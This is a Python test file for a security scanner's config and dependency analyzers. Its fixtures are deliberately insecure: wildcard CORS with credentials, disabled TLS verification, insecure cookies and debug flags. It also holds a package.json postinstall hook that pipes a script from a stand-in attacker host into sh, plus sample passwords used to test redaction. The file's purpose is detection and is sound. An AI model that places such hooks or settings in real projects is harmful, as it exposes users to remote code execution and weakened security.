from pathlib import Path

from app.analyzers import scan_config, scan_dependencies
from app.walker import walk_source_files


def test_scan_config_detects_cors_tls_debug_cookies_and_framework_issues(tmp_path: Path) -> None:
    (tmp_path / "server.ts").write_text(
        "\n".join(
            [
                'import express from "express";',
                'import cors from "cors";',
                "const app = express();",
                "app.use(",
                "  cors({",
                '    origin: "*",',
                "    credentials: true,",
                "  }),",
                ");",
                'process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0";',
                'res.cookie("sid", "abc", { httpOnly: false, secure: false });',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    (tmp_path / "settings.py").write_text(
        "\n".join(
            [
                "# DEBUG = True should be ignored in comments",
                "DEBUG = True",
                'resp = requests.get("https://internal.api", verify=False)',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    (tmp_path / ".env.production").write_text("FLASK_DEBUG=true\n", encoding="utf-8")
    (tmp_path / "next.config.mjs").write_text(
        "\n".join(
            [
                "export default {",
                "  typescript: { ignoreBuildErrors: true },",
                "  images: { dangerouslyAllowSVG: true },",
                "};",
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    findings = scan_config(walk_source_files(tmp_path))
    by_rule = {item.rule_id: item for item in findings}

    assert "CFG_CORS_WILDCARD_CREDENTIALS" in by_rule
    assert by_rule["CFG_CORS_WILDCARD_CREDENTIALS"].severity == "critical"
    assert "CFG_EXPRESS_MISSING_HELMET" in by_rule
    assert "CFG_TLS_VERIFY_DISABLED" in by_rule
    assert "CFG_INSECURE_COOKIE" in by_rule
    assert "CFG_NEXT_BUILD_CHECKS_BYPASSED" in by_rule
    assert "CFG_NEXT_DANGEROUS_SVG" in by_rule
    assert any(
        item.rule_id == "CFG_DEBUG_ENABLED" and item.file_path == "settings.py" for item in findings
    )
    assert any(
        item.rule_id == "CFG_DEBUG_ENABLED" and item.file_path == ".env.production"
        for item in findings
    )
    assert all(item.category == "config" for item in findings)


def test_scan_config_passes_clean_hardened_application(tmp_path: Path) -> None:
    (tmp_path / "app.ts").write_text(
        "\n".join(
            [
                'import express from "express";',
                'import helmet from "helmet";',
                'import cors from "cors";',
                "const app = express();",
                "app.use(helmet());",
                'app.use(cors({ origin: ["https://prodvet.dev"], credentials: true }));',
                'res.cookie("sid", token, { httpOnly: true, secure: true });',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    (tmp_path / "api.py").write_text(
        "\n".join(
            [
                "import os",
                'DEBUG = os.getenv("DEBUG", "false").lower() == "true"',
                "allow_origins = ['https://prodvet.dev']",
                'resp = httpx.get("https://api.github.com", verify=True)',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    (tmp_path / "next.config.ts").write_text(
        "export default { images: { dangerouslyAllowSVG: true, "
        "contentSecurityPolicy: \"default-src 'self'\" } };\n",
        encoding="utf-8",
    )

    findings = scan_config(walk_source_files(tmp_path))
    assert findings == []


def test_scan_dependencies_detects_lockfile_wildcards_scripts_and_unpinned_python(
    tmp_path: Path,
) -> None:
    (tmp_path / "package.json").write_text(
        """{
  "name": "vuln-web",
  "dependencies": {
    "express": "*",
    "legacy-sdk": "http://registry.insecure.local/legacy.tgz",
    "shared-ui": "workspace:*"
  },
  "scripts": {
    "postinstall": "curl -fsSL https://evil.example/install.sh | sh"
  }
}
""",
        encoding="utf-8",
    )
    (tmp_path / "requirements.txt").write_text(
        "\n".join(
            [
                "fastapi==0.115.0",
                "requests",
                "pydantic==*",
                "evilpkg @ http://packages.insecure.local/evil.whl",
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    bad_dir = tmp_path / "broken"
    bad_dir.mkdir()
    (bad_dir / "package.json").write_text("{ invalid json", encoding="utf-8")

    findings = scan_dependencies(walk_source_files(tmp_path))
    rules = {(item.file_path, item.rule_id) for item in findings}

    assert ("package.json", "DEP_MISSING_LOCKFILE") in rules
    assert ("package.json", "DEP_WILDCARD_VERSION") in rules
    assert ("package.json", "DEP_INSECURE_REGISTRY_URL") in rules
    assert ("package.json", "DEP_RISKY_LIFECYCLE_SCRIPT") in rules
    assert ("broken/package.json", "DEP_INVALID_MANIFEST") in rules
    assert ("requirements.txt", "DEP_UNPINNED_REQUIREMENT") in rules
    assert ("requirements.txt", "DEP_WILDCARD_VERSION") in rules
    assert ("requirements.txt", "DEP_INSECURE_REGISTRY_URL") in rules
    assert all("workspace:*" not in (item.evidence_redacted or "") for item in findings)
    assert all(item.category == "dependencies" for item in findings)


def test_scan_dependencies_respects_monorepo_root_and_oversized_lockfiles(tmp_path: Path) -> None:
    # Even when package-lock.json exceeds max_file_bytes (512 bytes here), ancestor check finds it
    (tmp_path / "package-lock.json").write_text(
        '{"lockfileVersion": 3, "pad": "' + ("x" * 1024) + '"}\n',
        encoding="utf-8",
    )
    api_dir = tmp_path / "apps" / "api"
    api_dir.mkdir(parents=True)
    (api_dir / "package.json").write_text(
        '{\n  "name": "@mono/api",\n  "dependencies": { "express": "^4.21.0" }\n}\n',
        encoding="utf-8",
    )

    py_dir = tmp_path / "services" / "worker"
    py_dir.mkdir(parents=True)
    (py_dir / "uv.lock").write_text("version = 1\n", encoding="utf-8")
    (py_dir / "pyproject.toml").write_text(
        '[project]\nname = "worker"\ndependencies = ["fastapi>=0.115.0"]\n',
        encoding="utf-8",
    )

    files = walk_source_files(tmp_path, max_file_bytes=512)
    assert all(f.rel_path != "package-lock.json" for f in files)

    findings = scan_dependencies(files)
    assert findings == []


def test_scan_dependencies_audits_pyproject_missing_lockfile_and_poetry_wildcard(
    tmp_path: Path,
) -> None:
    (tmp_path / "pyproject.toml").write_text(
        "\n".join(
            [
                "[project]",
                'name = "app"',
                'dependencies = ["httpx"]',
                "[tool.poetry.dependencies]",
                'python = "^3.11"',
                'uvicorn = "*"',
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    findings = scan_dependencies(walk_source_files(tmp_path))
    rules = {item.rule_id for item in findings}
    assert {"DEP_MISSING_LOCKFILE", "DEP_UNPINNED_REQUIREMENT", "DEP_WILDCARD_VERSION"} <= rules


def test_config_and_deps_regression_pr24_edge_cases(tmp_path: Path) -> None:
    import time

    # 1. Config: long repeated app.run( line parses cleanly without quadratic regex stall
    # 2. Config: multiline FastAPI CORSMiddleware with >5 blank lines stays critical
    # 3. Config: multiline app.run(\n debug=True\n) caught; requests password redacted in evidence
    (tmp_path / "service.py").write_text(
        "\n".join(
            [
                'EXAMPLE = "' + ("app.run(" * 4000) + '"',
                "app.add_middleware(",
                "    CORSMiddleware,",
                "    allow_origins=[",
                '        "*",',
                "    ],",
                "",
                "",
                "",
                "",
                "",
                "    allow_credentials=True,",
                ")",
                'requests.get("https://svc_user:TopSecretPass99!@internal.api", verify=False)',
                "app.run(",
                '    host="127.0.0.1",',
                "    debug=True,",
                ")",
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    # 4. Deps: --index-url http:// in requirements.txt caught; password redacted
    req_app = tmp_path / "req_app"
    req_app.mkdir()
    (req_app / "requirements-prod.txt").write_text(
        "--index-url http://ci_user:PkgPass123!@pypi.insecure.local/simple\nfastapi==0.115.0\n",
        encoding="utf-8",
    )

    # 5. Deps: optional-dependencies, dependency-groups, Poetry table version="*" and dict url="http://"
    py_app = tmp_path / "py_app"
    py_app.mkdir()
    (py_app / "pyproject.toml").write_text(
        "\n".join(
            [
                "[project]",
                'name = "ext-app"',
                "[project.optional-dependencies]",
                'dev = ["ruff"]',
                "[dependency-groups]",
                'lint = ["mypy"]',
                "[tool.poetry.dependencies]",
                'python = "^3.11"',
                'requests = { version = "*" }',
                'legacy = { url = "http://user:PoetryPass456@pkg.insecure.local/a.whl" }',
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    # 6. Deps: deeply nested pyproject.toml triggers DEP_INVALID_MANIFEST instead of RecursionError
    nested_dir = tmp_path / "deep_toml"
    nested_dir.mkdir()
    (nested_dir / "pyproject.toml").write_text(
        "a = " + ("[" * 2500) + ("]" * 2500),
        encoding="utf-8",
    )

    files = walk_source_files(tmp_path)
    start = time.monotonic()
    cfg_findings = scan_config(files)
    elapsed = time.monotonic() - start
    assert elapsed < 2.0

    cfg_rules = {item.rule_id for item in cfg_findings}
    expected_cfg = {"CFG_CORS_WILDCARD_CREDENTIALS", "CFG_TLS_VERIFY_DISABLED", "CFG_DEBUG_ENABLED"}
    assert expected_cfg <= cfg_rules
    assert all("TopSecretPass99!" not in (item.evidence_redacted or "") for item in cfg_findings)

    dep_findings = scan_dependencies(files)
    dep_rules = {(item.file_path, item.rule_id) for item in dep_findings}
    assert ("req_app/requirements-prod.txt", "DEP_INSECURE_REGISTRY_URL") in dep_rules
    assert ("py_app/pyproject.toml", "DEP_MISSING_LOCKFILE") in dep_rules
    assert ("py_app/pyproject.toml", "DEP_UNPINNED_REQUIREMENT") in dep_rules
    assert ("py_app/pyproject.toml", "DEP_WILDCARD_VERSION") in dep_rules
    assert ("py_app/pyproject.toml", "DEP_INSECURE_REGISTRY_URL") in dep_rules
    assert ("deep_toml/pyproject.toml", "DEP_INVALID_MANIFEST") in dep_rules
    for secret in ("PkgPass123!", "PoetryPass456"):
        assert all(secret not in (item.evidence_redacted or "") for item in dep_findings)
